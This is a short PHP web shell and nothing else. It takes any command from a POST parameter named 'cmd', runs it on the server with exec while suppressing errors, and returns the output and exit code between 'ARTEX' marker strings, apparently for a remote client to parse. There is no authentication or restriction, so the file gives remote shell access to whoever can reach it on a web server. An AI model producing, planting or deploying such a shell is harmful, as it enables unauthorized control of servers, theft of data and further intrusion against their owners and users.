<?php
$cmd=isset($_POST['cmd'])?$_POST['cmd']:'';
$marker='X';
if(preg_match('/__ARTEX_S_([A-Za-z0-9]+)__/',$cmd,$m)){$marker=$m[1];}
$real=$cmd;
$p=strpos($cmd,'; __artex_e=$?');
if($p!==false){$real=substr($cmd,0,$p);}
$real=trim($real);
if(stripos($real,'2>&1')===false){$real=$real.' 2>&1';}
$lines=array();$code=0;
@exec($real,$lines,$code);
$out=implode("\n",$lines);
echo $out;
echo "\n__ARTEX_S_".$marker."__\n".$code."\n__ARTEX_E_".$marker."__";
?>
